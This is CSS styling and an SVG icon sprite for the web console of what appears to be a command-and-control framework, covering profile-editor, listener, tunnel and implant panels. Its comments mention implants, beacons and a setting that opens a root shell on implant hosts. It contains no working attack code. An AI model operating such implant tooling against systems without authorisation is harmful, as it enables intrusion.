.c2pe-tut-hdr .chevron{font-size:10px;color:var(--text2);transition:transform .2s}
.c2pe-tut-section.open .chevron{transform:rotate(90deg)}
.c2pe-tut-body{display:none;padding:0 12px 10px;font-size:11px;color:var(--text2);line-height:1.5}
.c2pe-tut-section.open .c2pe-tut-body{display:block}
.c2pe-tut-body code{background:rgba(255,255,255,0.06);padding:1px 4px;border-radius:2px;font-size:10px;color:var(--text)}
.c2pe-tut-body pre{background:var(--sunken);padding:8px;border-radius:4px;font-size:10px;line-height:1.5;overflow-x:auto;margin:6px 0;color:var(--text)}
.c2pe-tut-body table{width:100%;border-collapse:collapse;margin:6px 0;font-size:10px}
.c2pe-tut-body th,.c2pe-tut-body td{text-align:left;padding:3px 6px;border-bottom:1px solid rgba(255,255,255,0.06)}
.c2pe-tut-body th{color:var(--text);font-weight:600}
.c2pe-tut-body h4{margin:8px 0 4px;color:var(--text);font-size:11px}
.c2pe-hl-comment{color:#6a9955}
.c2pe-hl-string{color:#ce9178}
.c2pe-hl-keyword{color:#569cd6}
.c2pe-hl-block{color:#c586c0}
.c2pe-hl-transform{color:#dcdcaa}
.c2pe-hl-directive{color:#4ec9b0}
.c2pe-profile-btn{border-color:rgba(197,134,192,0.4)!important;color:#c586c0!important}
.c2pe-profile-btn:hover{background:rgba(197,134,192,0.1)!important}
.c2pe-badge{display:inline-block;background:rgba(197,134,192,0.15);color:#c586c0;font-size:9px;padding:1px 6px;border-radius:8px;margin-left:6px}
.burp-overlay{position:fixed;inset:0;background:rgba(4,6,11,0.62);backdrop-filter:var(--glass-strong);-webkit-backdrop-filter:var(--glass-strong);z-index:10001;display:flex;align-items:center;justify-content:center}
.burp-panel{background:var(--surface);border:1px solid var(--border);border-radius:10px;backdrop-filter:var(--glass);-webkit-backdrop-filter:var(--glass);box-shadow:0 18px 54px rgba(0,0,0,0.62);width:720px;max-height:85vh;overflow-y:auto;padding:20px;position:relative}
.burp-panel h3{margin:0 0 14px;font-size:14px;font-weight:700;color:var(--text);display:flex;align-items:center;gap:9px;padding-bottom:10px;border-bottom:1px solid var(--hair)}
.burp-panel h3 .ico{font-size:17px;color:var(--red)}
.burp-panel .burp-row{display:flex;gap:12px;margin-bottom:10px}
.burp-panel .burp-col{flex:1;display:flex;flex-direction:column;gap:4px}
.burp-panel .burp-col label{font-size:11px;color:var(--text2);font-weight:600}
.burp-panel textarea{width:100%;height:180px;background:var(--sunken);border:1px solid var(--hair);color:var(--text);font-family:'Cascadia Code','Fira Code','SF Mono',monospace;font-size:11px;padding:8px;border-radius:4px;resize:vertical}
.burp-panel .burp-opts{display:grid;grid-template-columns:1fr 1fr 1fr;gap:8px;margin:10px 0}
.burp-panel .burp-opts label{font-size:10px;color:var(--text2)}
.burp-panel .burp-opts select,.burp-panel .burp-opts input{background:var(--sunken);border:1px solid var(--hair);color:var(--text);padding:4px 6px;border-radius:3px;font-size:11px;font-family:inherit}
.burp-panel .burp-section{font-size:11px;color:var(--text);font-weight:600;margin:12px 0 6px;padding-bottom:4px;border-bottom:1px solid rgba(255,255,255,0.08)}
.burp-panel .burp-actions{display:flex;gap:8px;justify-content:flex-end;margin-top:14px}
.burp-panel .burp-actions button{display:inline-flex;align-items:center;gap:6px;padding:6px 16px;border-radius:5px;font-size:11px;cursor:pointer;border:1px solid var(--hair);background:var(--surface2);color:var(--text);font-family:inherit;transition:all 0.15s}
.burp-panel .burp-actions .burp-generate{border-color:rgba(255,26,26,0.4);color:var(--red)}
.burp-panel .burp-actions .burp-generate:hover{background:rgba(255,26,26,0.1)}
.c2pe-lib-overlay{position:fixed;inset:0;background:rgba(4,6,11,0.62);backdrop-filter:var(--glass-strong);-webkit-backdrop-filter:var(--glass-strong);z-index:10001;display:flex;align-items:center;justify-content:center}
.c2pe-lib-panel{background:var(--surface);border:1px solid var(--border);border-radius:10px;backdrop-filter:var(--glass);-webkit-backdrop-filter:var(--glass);box-shadow:0 18px 54px rgba(0,0,0,0.62);width:780px;max-height:85vh;display:flex;flex-direction:column;overflow:hidden;position:relative}
.c2pe-lib-hdr{display:flex;align-items:center;gap:10px;padding:14px 46px 14px 16px;border-bottom:1px solid var(--hair);flex-shrink:0}
.c2pe-lib-hdr h3{margin:0;font-size:14px;font-weight:700;color:var(--text);flex:1;display:flex;align-items:center;gap:9px}
.c2pe-lib-hdr h3 .ico{font-size:17px;color:var(--red)}
.c2pe-lib-hdr input{background:var(--sunken);border:1px solid var(--hair);color:var(--text);padding:5px 10px;border-radius:4px;font-size:11px;width:200px;font-family:inherit}
.c2pe-lib-grid{display:grid;grid-template-columns:1fr 1fr;gap:10px;padding:14px 16px;overflow-y:auto;flex:1}
.c2pe-lib-card{background:rgba(255,255,255,0.03);border:1px solid rgba(255,255,255,0.08);border-radius:6px;padding:12px;cursor:pointer;transition:border-color .15s,background .15s}
.c2pe-lib-card:hover{border-color:rgba(197,134,192,0.5);background:rgba(197,134,192,0.04)}
.c2pe-lib-card h4{margin:0 0 4px;font-size:12px;color:var(--text);display:flex;align-items:center;gap:6px}
.c2pe-lib-card h4 .lib-icon{font-size:15px;color:#c586c0;display:inline-flex;align-items:center}
.c2pe-lib-card p{margin:0 0 6px;font-size:10px;color:var(--text2);line-height:1.4}
.c2pe-lib-tags{display:flex;gap:4px;flex-wrap:wrap}
.c2pe-lib-tag{font-size:9px;padding:1px 6px;border-radius:3px;background:rgba(255,255,255,0.06);color:var(--text2)}
.c2pe-lib-tag.t-cdn{background:rgba(86,156,198,0.12);color:var(--blue)}
.c2pe-lib-tag.t-saas{background:rgba(197,134,192,0.12);color:#c586c0}
.c2pe-lib-tag.t-api{background:rgba(78,201,176,0.12);color:var(--green)}
.c2pe-lib-tag.t-web{background:rgba(206,145,120,0.12);color:var(--orange)}
.bgen-flow-toggle{display:flex;align-items:center;gap:6px;cursor:pointer;padding:6px 0 2px;font-size:11px;color:var(--text2);user-select:none;border:none;background:none;font-family:inherit;width:100%}
.bgen-flow-toggle:hover{color:var(--text)}
.bgen-flow-toggle .chevron{font-size:9px;transition:transform .2s}
.bgen-flow-toggle.open .chevron{transform:rotate(90deg)}
.bgen-flow-wrap{display:none;padding:8px 0 4px}
.bgen-flow-toggle.open+.bgen-flow-wrap{display:block}
.bflow{display:flex;flex-direction:column;align-items:center;gap:0}
.bflow-node{background:rgba(255,255,255,0.03);border:1px solid rgba(255,255,255,0.1);border-radius:6px;padding:8px 12px;width:100%;display:flex;align-items:center;gap:10px;font-size:11px}
.bflow-node.active{border-color:var(--red);background:rgba(255,26,26,0.06)}
.bflow-node.profile{border-color:rgba(197,134,192,0.5);cursor:pointer}
.bflow-node.profile:hover{background:rgba(197,134,192,0.08)}
.bflow-node.burp{border-color:rgba(206,145,120,0.5);cursor:pointer}
.bflow-node.burp:hover{background:rgba(206,145,120,0.08)}
.bflow-node.lint{border-color:rgba(78,201,176,0.4)}
.bflow-node.gen{border-color:rgba(77,170,87,0.5)}
.bflow-icon{font-size:16px;flex-shrink:0;color:var(--text2)}
.bflow-body{flex:1;min-width:0}
.bflow-title{font-weight:600;font-size:11px;color:var(--text)}
.bflow-desc{font-size:10px;color:var(--text2);margin-top:1px}
.bflow-arrow{display:flex;flex-direction:column;align-items:center;padding:2px 0;color:var(--text2)}
.bflow-arrow svg{display:block}
.bflow-arrow-line{width:1px;height:8px;background:rgba(255,255,255,0.12)}
.bflow-split{display:flex;gap:6px;width:100%}
.bflow-split .bflow-node{flex:1}
.bflow-or{display:flex;align-items:center;gap:0;width:100%;padding:2px 0}
.bflow-or-line{flex:1;height:1px;background:rgba(255,255,255,0.08)}
.bflow-or-badge{font-size:8px;color:var(--text2);padding:1px 8px;border:1px solid rgba(255,255,255,0.08);border-radius:8px;text-transform:uppercase;letter-spacing:0.04em}

/* Token prompt */
#token-gate{position:fixed;inset:0;z-index:200;display:none;align-items:center;justify-content:center;background:rgba(4,6,11,0.72);backdrop-filter:var(--glass-strong);-webkit-backdrop-filter:var(--glass-strong)}
#token-gate.open{display:flex}
.tg-box{width:360px;padding:22px 24px;background:var(--surface);border:1px solid var(--border);border-radius:10px;backdrop-filter:var(--glass);-webkit-backdrop-filter:var(--glass);box-shadow:0 18px 54px rgba(0,0,0,0.62);display:flex;flex-direction:column;gap:10px}
.tg-box h2{font-size:15px;color:var(--red);letter-spacing:0.04em;display:flex;align-items:center;gap:9px}
.tg-box p{font-size:12px;color:var(--text2);line-height:1.5}
.tg-box input{padding:8px 10px;background:var(--sunken);color:var(--text);border:1px solid var(--border);border-radius:4px;font-family:var(--mono);font-size:12px}
.tg-box button{padding:7px 12px;background:var(--red-dim);color:#fff;border:0;border-radius:4px;font-weight:600;cursor:pointer}
#tg-error{color:#ff6666;font-size:12px;display:none}

/* ── The listener console ──
   A full-area view beside the terminal, in the page's own vocabulary:
   panes of glass over the wallpaper, a hairline between rows, red for
   what leads and the beret's olive for what is chosen. It is a sibling of
   #content, so it carries its own header. */
.lc-view{
  flex:1;min-width:0;display:flex;flex-direction:column;gap:0;
  background:var(--surface);
  backdrop-filter:var(--glass);-webkit-backdrop-filter:var(--glass);
  overflow:hidden;
}
.lc-view[hidden]{display:none}
.lc-head{
  display:flex;align-items:center;gap:10px;padding:8px 12px;
  border-bottom:1px solid var(--border);
}
.lc-grow{flex:1}
.lc-switch{display:flex;gap:4px}
.lc-tab{
  font-family:var(--mono);font-size:11px;padding:3px 10px;
  background:var(--surface2);color:var(--text2);
  border:1px solid var(--hair);border-radius:4px;cursor:pointer;
}
.lc-tab:hover{color:var(--text)}
.lc-tab.on{
  color:var(--olive);border-color:var(--olive-dim);
  background:rgba(135,175,106,0.10);
}
.lc-count,.lc-auto{font-family:var(--mono);font-size:11px;color:var(--text2)}
.lc-tools{display:flex;flex-wrap:wrap;gap:6px;padding:8px 12px}
.lc-tools button{
  font-family:var(--mono);font-size:11px;padding:4px 10px;
  background:var(--surface2);color:var(--text);
  border:1px solid var(--hair);border-radius:4px;cursor:pointer;
  display:inline-flex;align-items:center;gap:5px;
}
.lc-tools button:hover:not(:disabled){border-color:var(--red-dim);color:#fff}
.lc-tools button:disabled{opacity:0.4;cursor:not-allowed}
.lc-tools button.lc-primary{color:var(--red);border-color:rgba(255,26,26,0.45)}
/* A primary that cannot be pressed gives up its accent. `opacity:0.4`
   alone leaves the red reading as "do this first" -- which is what the
   tunnel console's New tunnel server does when a tunnel server already
   exists, the first disabled primary in this page. Measured against the
   others in the same bar: at 0.4 the red still drew the eye past an
   enabled Stop beside it. */
.lc-tools button.lc-primary:disabled{color:var(--text2);border-color:var(--hair)}
.lc-table-wrap{flex:1;min-height:0;overflow:auto;padding:0 12px}
.lc-table{width:100%;border-collapse:collapse;font-family:var(--mono);font-size:11px}
.lc-table th{
  text-align:left;font-weight:600;color:var(--text2);font-size:10px;
  letter-spacing:0.5px;text-transform:uppercase;padding:4px 8px;
  border-bottom:1px solid var(--hair);position:sticky;top:0;
  background:var(--raised);white-space:nowrap;
}
.lc-table th[data-lc-sort]{cursor:pointer}
.lc-table th[data-lc-sort]:hover{color:var(--text)}
.lc-table td{
  padding:5px 8px;border-bottom:1px solid rgba(255,255,255,0.04);
  white-space:nowrap;vertical-align:top;
}
.lc-table tbody tr{cursor:pointer}
.lc-table tbody tr:hover td{background:var(--bg2)}
.lc-table tbody tr.on td{background:rgba(255,26,26,0.07)}
.lc-table tbody tr.lc-builtin td{color:var(--text2)}
.lc-sub{display:block;color:var(--text2);font-size:10px}
.lc-dot{
  display:inline-block;width:7px;height:7px;border-radius:50%;
  margin-right:6px;vertical-align:middle;
}
.lc-dot.up{background:var(--green);box-shadow:0 0 6px rgba(51,255,51,0.5)}
.lc-dot.quiet{background:var(--yellow)}
.lc-dot.down{background:var(--orange)}
.lc-dot.idle{background:var(--text2)}
.lc-detail{
  border-top:1px solid var(--border);padding:7px 12px;min-height:20px;
  font-family:var(--mono);font-size:11px;color:var(--text2);
  background:var(--sunken);
}
.lc-detail strong{color:var(--text)}
.lc-empty{padding:18px 12px;color:var(--text2);font-size:12px}
/* The create form. Two fields outside the fold, everything else in it. */
.lc-new label{display:block;font-size:11px;color:var(--text2);margin:6px 0 0}
.lc-new input,.lc-new select{
  width:100%;margin-top:3px;font-family:var(--mono);font-size:11px;
  padding:5px 7px;background:var(--sunken);color:var(--text);
  border:1px solid var(--hair);border-radius:4px;
}
.lc-new .lc-two{display:flex;gap:8px}
.lc-new .lc-two label{flex:1}
.lc-new details{margin-top:10px}
.lc-new summary{
  font-size:11px;color:var(--olive);cursor:pointer;
  padding:4px 0;list-style:none;
}
.lc-new summary::-webkit-details-marker{display:none}
.lc-new summary:before{
  content:"\25B8";color:var(--olive-dim);margin-right:6px;
}
.lc-new details[open] summary:before{content:"\25BE"}
.lc-note{font-size:10px;color:var(--yellow);margin:6px 0 0}
.lc-refusal{
  font-family:var(--mono);font-size:11px;color:var(--red);
  background:rgba(255,26,26,0.08);border:1px solid rgba(255,26,26,0.3);
  border-radius:4px;padding:6px 8px;margin:10px 0 0;white-space:pre-wrap;
}
.lc-actions{display:flex;gap:8px;margin-top:12px}
.lc-actions button{
  font-family:var(--mono);font-size:11px;padding:5px 12px;cursor:pointer;
  background:var(--surface2);color:var(--text);
  border:1px solid var(--hair);border-radius:4px;
}
.lc-actions button.lc-primary{color:var(--red);border-color:rgba(255,26,26,0.45)}
.lc-actions button:disabled{opacity:0.4;cursor:not-allowed}
/* The header's listener pills. */
.lc-pill{
  display:inline-flex;align-items:center;gap:5px;
  font-family:var(--mono);font-size:10px;color:var(--text2);
  background:var(--surface2);border:1px solid var(--hair);
  border-radius:9px;padding:2px 8px;cursor:pointer;
}
.lc-pill:hover{color:var(--text);border-color:var(--red-dim)}
.lc-pill.due{color:var(--olive);border-color:var(--olive-dim)}
.lc-pill.overdue{color:var(--yellow);border-color:rgba(255,204,0,0.45)}
.lc-pills{display:inline-flex;gap:5px;align-items:center}
/* The tunnel console's server strip, above the endpoint table. The
   tunnel is one object per deployment -- one implant-facing port, one
   port table, one key store -- so it is not a row in that table: a row
   for it would be mostly empty and would invite a second one. It borrows
   the console's own vocabulary for everything it can and adds three
   bands of its own, for the three things only this object has to say:
   what is missing, why it did not come up, and whether shell sessions
   are being written down. */
.tc-strip{
  margin:8px 12px 0;padding:9px 11px;border:1px solid var(--hair);
  border-radius:6px;background:var(--surface2);
  font-family:var(--mono);font-size:11px;color:var(--text2);
}
.tc-strip b{color:var(--text)}
.tc-facts{display:flex;flex-wrap:wrap;gap:3px 14px;align-items:baseline}
.tc-facts>span{white-space:nowrap}
/* A setting this console deliberately does not offer. The shell port
   range opens a root shell on the implant host and is switched on by
   writing it into raccoon.yaml and nowhere else, so its absence is
   reported in the colour of a warning rather than as an empty field. */
.tc-miss{
  margin-top:7px;padding-left:8px;border-left:2px solid var(--yellow);
  color:var(--text2);
}
.tc-miss b{color:var(--yellow)}
.tc-fail{
  margin-top:7px;padding-left:8px;border-left:2px solid var(--red);
  color:var(--red);
}
.tc-rec{color:var(--red)}
/* The crown on the drop-box, in the two places that wear it: the
   endpoint's row and its card. The drop-box is the endpoint with no
   beacon above it -- normally on the operator's own hardware implant,
   started from its own systemd unit, which is where one comes from but
   not what the crown rests on -- and it is the only thing that can know
   that -- the row reads `unlinked` either way -- so it announces it and
   this is where the announcement is drawn.
   The gold never carries the meaning on its own, which is the rule
   `listenerHealth` states: the crown is a drawing with a name, the card
   prints the word beside it, and the row takes a --gold-dim edge down
   its first cell so a reader who cannot tell this hue from the --yellow
   of a warning still sees the row is marked. That cell gives 2px of its
   8px padding back for the edge: without it the one marked row's
   identity sat 2px right of every other row's, and a column that is
   straight except on one line reads as a rendering fault. */
.tc-crown{color:var(--gold)}
tr.tc-royal .tc-crown{margin-right:5px}
tr.tc-royal td:first-child strong{color:var(--gold)}
tr.tc-royal td:first-child{border-left:2px solid var(--gold-dim);padding-left:6px}
/* The table takes what it needs and the card takes the rest. The
   listeners' `.lc-table-wrap` is `flex:1` because their detail area is
   one line of prose; here it is a card forty lines tall, and a table of
   one row that claimed the whole height left a hand's width of empty
   console between the row and the card it describes. */
#tunnel-view .lc-table-wrap{flex:0 1 auto;max-height:45%}
.tc-detail{padding:0 12px 12px;overflow:auto;flex:1;min-height:0}
.oc-late{color:var(--yellow);margin-left:4px}
</style>
<link rel="stylesheet" href="/static/agent.css">
</head>
<body>
<!-- The icon sprite.
     One <symbol> per drawing, referenced from everywhere with
     <svg class="ico"><use href="#i-NAME"></use></svg> -- from the static
     markup below and, through ico(), from the ~150 places the script
     builds markup. Before 2026-12-01 those places carried emoji: 50
     distinct numeric entities and 25 literal code points, each painted by
     whatever emoji font the host had, in whatever colour that font chose.
     The page's own red and its 11px type had no say over any of them.
     These take `currentColor` and the font size of the text beside them.
     Drawn here, by hand, in one style: 24x24, 1.6 stroke, round caps and
     joins, no fill unless the fill IS the drawing. No web font, no sprite
     sheet, nothing fetched -- the sprite is 6 KB of the page that already
     ships. -->
<svg id="icon-sprite" xmlns="http://www.w3.org/2000/svg" aria-hidden="true" focusable="false">
<symbol id="i-close" viewBox="0 0 24 24" stroke-width="1.8" stroke-linecap="round"><path d="M6.2 6.2 17.8 17.8M17.8 6.2 6.2 17.8"/></symbol>
<symbol id="i-check" viewBox="0 0 24 24" stroke-width="1.9" stroke-linecap="round" stroke-linejoin="round"><path d="M4.8 12.8 9.6 17.6 19.2 6.6"/></symbol>
<symbol id="i-x-circle" viewBox="0 0 24 24" stroke-width="1.6" stroke-linecap="round"><circle cx="12" cy="12" r="8.6"/><path d="M9.2 9.2 14.8 14.8M14.8 9.2 9.2 14.8"/></symbol>
<symbol id="i-warn" viewBox="0 0 24 24" stroke-width="1.6" stroke-linecap="round" stroke-linejoin="round"><path d="M12 3.6 2.4 20.4h19.2z"/><path d="M12 9.4v4.8M12 17.4h.01"/></symbol>
<symbol id="i-bell" viewBox="0 0 24 24" stroke-width="1.6" stroke-linecap="round" stroke-linejoin="round"><path d="M6.4 16.4V11a5.6 5.6 0 0 1 11.2 0v5.4l1.7 2.4H4.7z"/><path d="M9.9 21.2h4.2"/></symbol>
<symbol id="i-gear" viewBox="0 0 24 24" stroke-width="1.6" stroke-linecap="round" stroke-linejoin="round"><circle cx="12" cy="12" r="3.2"/><path d="M10.3 2.8h3.4l.4 2.5 2.1 1.2 2.3-1.1 1.7 2.9-1.9 1.7v2.4l1.9 1.7-1.7 2.9-2.3-1.1-2.1 1.2-.4 2.5h-3.4l-.4-2.5-2.1-1.2-2.3 1.1L3.8 16l1.9-1.7v-2.4L3.8 10.2l1.7-2.9 2.3 1.1 2.1-1.2z"/></symbol>
<symbol id="i-rocket" viewBox="0 0 24 24" stroke-width="1.6" stroke-linecap="round" stroke-linejoin="round"><path d="M13.3 3.9c3.3-1.4 6.5-1.3 6.5-1.3s.1 3.2-1.3 6.5c-1.3 2.9-3.5 5.3-6.3 7.1l-4.4-4.4c1.8-2.8 4.3-5 7.5-7.9z"/><circle cx="15.1" cy="8.9" r="1.6"/><path d="M8.5 12.6 5.3 11.4l2.6-2.6 2.6.4M11.4 15.5l1.2 3.2 2.6-2.6-.4-2.6M7 16.9c-1.1 1.1-1.4 4.1-1.4 4.1s3-.3 4.1-1.4"/></symbol>
<symbol id="i-antenna" viewBox="0 0 24 24" stroke-width="1.6" stroke-linecap="round"><path d="M5.5 15.6a9.2 9.2 0 0 1 0-9.2M8.5 13.6a5 5 0 0 1 0-5.2M18.5 6.4a9.2 9.2 0 0 1 0 9.2M15.5 8.4a5 5 0 0 1 0 5.2"/><circle cx="12" cy="11" r="1.8"/><path d="M12 12.8V21M9.2 21h5.6"/></symbol>
<symbol id="i-plug" viewBox="0 0 24 24" stroke-width="1.6" stroke-linecap="round" stroke-linejoin="round"><path d="M9.2 2.8v5.2M14.8 2.8v5.2"/><path d="M6.4 8h11.2v3.2a5.6 5.6 0 0 1-11.2 0z"/><path d="M12 16.8V21.2"/></symbol>
<symbol id="i-gem" viewBox="0 0 24 24" stroke-width="1.5" stroke-linecap="round" stroke-linejoin="round"><path d="M7.2 3.6h9.6l4.2 6.2L12 20.4 2.98 9.8z"/><path d="M3 9.8h18M9.2 9.8 12 20.4l2.8-10.6M7.2 3.6l2 6.2M16.8 3.6l-2 6.2"/></symbol>
<symbol id="i-log" viewBox="0 0 24 24" stroke-width="1.6" stroke-linecap="round" stroke-linejoin="round"><path d="M3.4 5.2h17.2v13.6H3.4z"/><path d="M3.4 9h17.2"/><path d="M6.6 12.2h4.2M6.6 15.4h7.8"/></symbol>
<symbol id="i-doc" viewBox="0 0 24 24" stroke-width="1.6" stroke-linecap="round" stroke-linejoin="round"><path d="M6.4 3.2h7.6l4 4v13.6H6.4z"/><path d="M14 3.2v4h4"/><path d="M9 12.4h6M9 15.8h6M9 9h2.4"/></symbol>
<symbol id="i-code" viewBox="0 0 24 24" stroke-width="1.6" stroke-linecap="round" stroke-linejoin="round"><path d="M6.4 3.2h7.6l4 4v13.6H6.4z"/><path d="M14 3.2v4h4"/><path d="M11 11.8 9 14l2 2.2M13.2 11.8 15.2 14l-2 2.2"/></symbol>
<symbol id="i-lock" viewBox="0 0 24 24" stroke-width="1.6" stroke-linecap="round" stroke-linejoin="round"><path d="M5.4 10.4h13.2v10H5.4z"/><path d="M8.4 10.4V7.8a3.6 3.6 0 0 1 7.2 0v2.6"/></symbol>
<symbol id="i-unlock" viewBox="0 0 24 24" stroke-width="1.6" stroke-linecap="round" stroke-linejoin="round"><path d="M5.4 10.4h13.2v10H5.4z"/><path d="M8.4 10.4V7.8a3.6 3.6 0 0 1 6.9-1.4"/></symbol>
<symbol id="i-folder" viewBox="0 0 24 24" stroke-width="1.6" stroke-linecap="round" stroke-linejoin="round"><path d="M3.2 6.6a1.8 1.8 0 0 1 1.8-1.8h3.6l2.2 2.6h8a1.8 1.8 0 0 1 1.8 1.8v8.4a1.8 1.8 0 0 1-1.8 1.8H5a1.8 1.8 0 0 1-1.8-1.8z"/></symbol>
<symbol id="i-folder-open" viewBox="0 0 24 24" stroke-width="1.6" stroke-linecap="round" stroke-linejoin="round"><path d="M3.2 18.2V6.6A1.8 1.8 0 0 1 5 4.8h3.6l2.2 2.6h8a1.8 1.8 0 0 1 1.8 1.8v1.4"/><path d="M3.2 19.4 6.4 11.2h15.4l-3.2 8.2z"/></symbol>
<symbol id="i-upload" viewBox="0 0 24 24" stroke-width="1.6" stroke-linecap="round" stroke-linejoin="round"><path d="M12 16.4V3.8M7.4 8.4 12 3.8l4.6 4.6"/><path d="M4.4 15.6v2.8a1.8 1.8 0 0 0 1.8 1.8h11.6a1.8 1.8 0 0 0 1.8-1.8v-2.8"/></symbol>
<symbol id="i-download" viewBox="0 0 24 24" stroke-width="1.6" stroke-linecap="round" stroke-linejoin="round"><path d="M12 3.8v12.6M7.4 11.8 12 16.4l4.6-4.6"/><path d="M4.4 15.6v2.8a1.8 1.8 0 0 0 1.8 1.8h11.6a1.8 1.8 0 0 0 1.8-1.8v-2.8"/></symbol>
<symbol id="i-arrow-up" viewBox="0 0 24 24" stroke-width="1.7" stroke-linecap="round" stroke-linejoin="round"><path d="M12 20.4V4.4M5.6 10.8 12 4.4l6.4 6.4"/></symbol>
<symbol id="i-user" viewBox="0 0 24 24" stroke-width="1.6" stroke-linecap="round"><circle cx="12" cy="8.2" r="3.8"/><path d="M4.6 20.4a7.4 7.4 0 0 1 14.8 0"/></symbol>
<symbol id="i-key" viewBox="0 0 24 24" stroke-width="1.6" stroke-linecap="round"><circle cx="8" cy="15.9" r="3.9"/><path d="M10.8 13.1 19.6 4.3M16.4 7.5l2.4 2.4M18.8 5.1l2.2 2.2"/></symbol>
<symbol id="i-cpu" viewBox="0 0 24 24" stroke-width="1.6" stroke-linecap="round" stroke-linejoin="round"><path d="M7.2 7.2h9.6v9.6H7.2z"/><path d="M10.4 3.4v3.8M13.6 3.4v3.8M10.4 16.8v3.8M13.6 16.8v3.8M3.4 10.4h3.8M3.4 13.6h3.8M16.8 10.4h3.8M16.8 13.6h3.8"/></symbol>
<symbol id="i-list" viewBox="0 0 24 24" stroke-width="1.7" stroke-linecap="round"><path d="M9 6.4h11M9 12h11M9 17.6h11M4.4 6.4h.01M4.4 12h.01M4.4 17.6h.01"/></symbol>
<symbol id="i-shield" viewBox="0 0 24 24" stroke-width="1.6" stroke-linecap="round" stroke-linejoin="round"><path d="M12 3 20 5.8v5.6c0 4.4-3.2 8-8 9.6-4.8-1.6-8-5.2-8-9.6V5.8z"/><path d="M8.8 11.8 11.2 14.2 15.4 9.8"/></symbol>
<symbol id="i-globe" viewBox="0 0 24 24" stroke-width="1.6" stroke-linecap="round"><circle cx="12" cy="12" r="8.6"/><path d="M3.4 12h17.2"/><path d="M12 3.4c2.3 2.4 3.6 5.4 3.6 8.6S14.3 18.2 12 20.6C9.7 18.2 8.4 15.2 8.4 12S9.7 5.8 12 3.4z"/></symbol>
<symbol id="i-nodes" viewBox="0 0 24 24" stroke-width="1.6" stroke-linecap="round"><circle cx="12" cy="5.2" r="2.6"/><circle cx="5.2" cy="18.4" r="2.6"/><circle cx="18.8" cy="18.4" r="2.6"/><path d="M10.8 7.6 6.4 16M13.2 7.6 17.6 16M7.8 18.4h8.4"/></symbol>
<symbol id="i-swords" viewBox="0 0 24 24" stroke-width="1.6" stroke-linecap="round" stroke-linejoin="round"><path d="M19.6 4.4 6.6 17.4M19.6 4.4h-3.4M19.6 4.4v3.4M4.2 16.4l3.4 3.4"/><path d="M4.4 4.4 17.4 17.4M4.4 4.4h3.4M4.4 4.4v3.4M19.8 16.4l-3.4 3.4"/></symbol>
<symbol id="i-display" viewBox="0 0 24 24" stroke-width="1.6" stroke-linecap="round" stroke-linejoin="round"><path d="M3 4.6h18v11.6H3z"/><path d="M8.4 20.4h7.2M12 16.2v4.2"/></symbol>
<symbol id="i-sliders" viewBox="0 0 24 24" stroke-width="1.6" stroke-linecap="round"><path d="M3.6 7.6h9.6M18.4 7.6h2M3.6 16.4h3.2M12.4 16.4h8"/><circle cx="15.8" cy="7.6" r="2.4"/><circle cx="9.6" cy="16.4" r="2.4"/></symbol>
<symbol id="i-help" viewBox="0 0 24 24" stroke-width="1.6" stroke-linecap="round"><circle cx="12" cy="12" r="8.6"/><path d="M9.5 9.4a2.6 2.6 0 1 1 3.4 2.5c-.7.3-1 .9-1 1.6v.5"/><path d="M12 17.3h.01"/></symbol>
<symbol id="i-radar" viewBox="0 0 24 24" stroke-width="1.6" stroke-linecap="round"><path d="M12 3.4a8.6 8.6 0 1 0 8.6 8.6"/><path d="M12 7.4a4.6 4.6 0 1 0 4.6 4.6"/><path d="M12 12 19.4 5.6"/><circle cx="12" cy="12" r="1.4"/></symbol>
<symbol id="i-crown" viewBox="0 0 24 24" stroke-width="1.6" stroke-linecap="round" stroke-linejoin="round"><path d="M2.8 17.4 4.4 6.6l4.8 4.2L12 4.6l2.8 6.2 4.8-4.2 1.6 10.8z"/><path d="M3.6 20.4h16.8"/></symbol>
<symbol id="i-bolt" viewBox="0 0 24 24" stroke-width="1.6" stroke-linecap="round" stroke-linejoin="round"><path d="M13.6 2.6 5.4 13.8h5.2l-1 7.6 8.2-11.4h-5.2z"/></symbol>
<symbol id="i-save" viewBox="0 0 24 24" stroke-width="1.6" stroke-linecap="round" stroke-linejoin="round"><path d="M4.4 4.4h11.4l3.8 3.8v11.4H4.4z"/><path d="M8.2 4.4v4.4h6.6V4.4"/><path d="M8.2 13h6.6v6.6H8.2z"/></symbol>
<symbol id="i-search" viewBox="0 0 24 24" stroke-width="1.7" stroke-linecap="round"><circle cx="10.6" cy="10.6" r="6.4"/><path d="M15.4 15.4 20.4 20.4"/></symbol>
<symbol id="i-books" viewBox="0 0 24 24" stroke-width="1.6" stroke-linecap="round" stroke-linejoin="round"><path d="M3.8 4.6h6.2v14.8H3.8zM14 4.6h6.2v14.8H14z"/><path d="M3.8 8.4h6.2M14 8.4h6.2M10.4 19.4H14"/></symbol>
<symbol id="i-trash" viewBox="0 0 24 24" stroke-width="1.6" stroke-linecap="round" stroke-linejoin="round"><path d="M4.4 7h15.2M9.4 7V4.6h5.2V7"/><path d="M6.6 7l.9 12.2a1.6 1.6 0 0 0 1.6 1.5h5.8a1.6 1.6 0 0 0 1.6-1.5L17.4 7"/><path d="M10.6 11v6M13.4 11v6"/></symbol>
<symbol id="i-pencil" viewBox="0 0 24 24" stroke-width="1.6" stroke-linecap="round" stroke-linejoin="round"><path d="M16.4 3.8 20.2 7.6 8.5 19.3l-4.7.9.9-4.7z"/><path d="M14.2 6 18 9.8"/></symbol>
<symbol id="i-bomb" viewBox="0 0 24 24" stroke-width="1.6" stroke-linecap="round" stroke-linejoin="round"><circle cx="10.4" cy="14.6" r="6.2"/><path d="M14.9 10.1 17.6 7.4"/><path d="M17.6 7.4c0-1.8 1.4-3.2 3.2-3.2"/><path d="M15.6 4.4l.9 2.3 2.3.9"/></symbol>
<symbol id="i-clipboard" viewBox="0 0 24 24" stroke-width="1.6" stroke-linecap="round" stroke-linejoin="round"><path d="M9.2 4.6H6.8v16.2h10.4V4.6h-2.4"/><path d="M9.2 2.9h5.6v3.4H9.2z"/><path d="M9.4 11h5.2M9.4 14.6h5.2"/></symbol>
<symbol id="i-refresh" viewBox="0 0 24 24" stroke-width="1.6" stroke-linecap="round" stroke-linejoin="round"><path d="M19.8 9.6A8.4 8.4 0 0 0 5.4 6.6L3.6 8.4"/><path d="M3.6 4v4.4H8"/><path d="M4.2 14.4a8.4 8.4 0 0 0 14.4 3l1.8-1.8"/><path d="M20.4 20v-4.4H16"/></symbol>
<symbol id="i-plus" viewBox="0 0 24 24" stroke-width="1.8" stroke-linecap="round"><path d="M12 5.4v13.2M5.4 12h13.2"/></symbol>
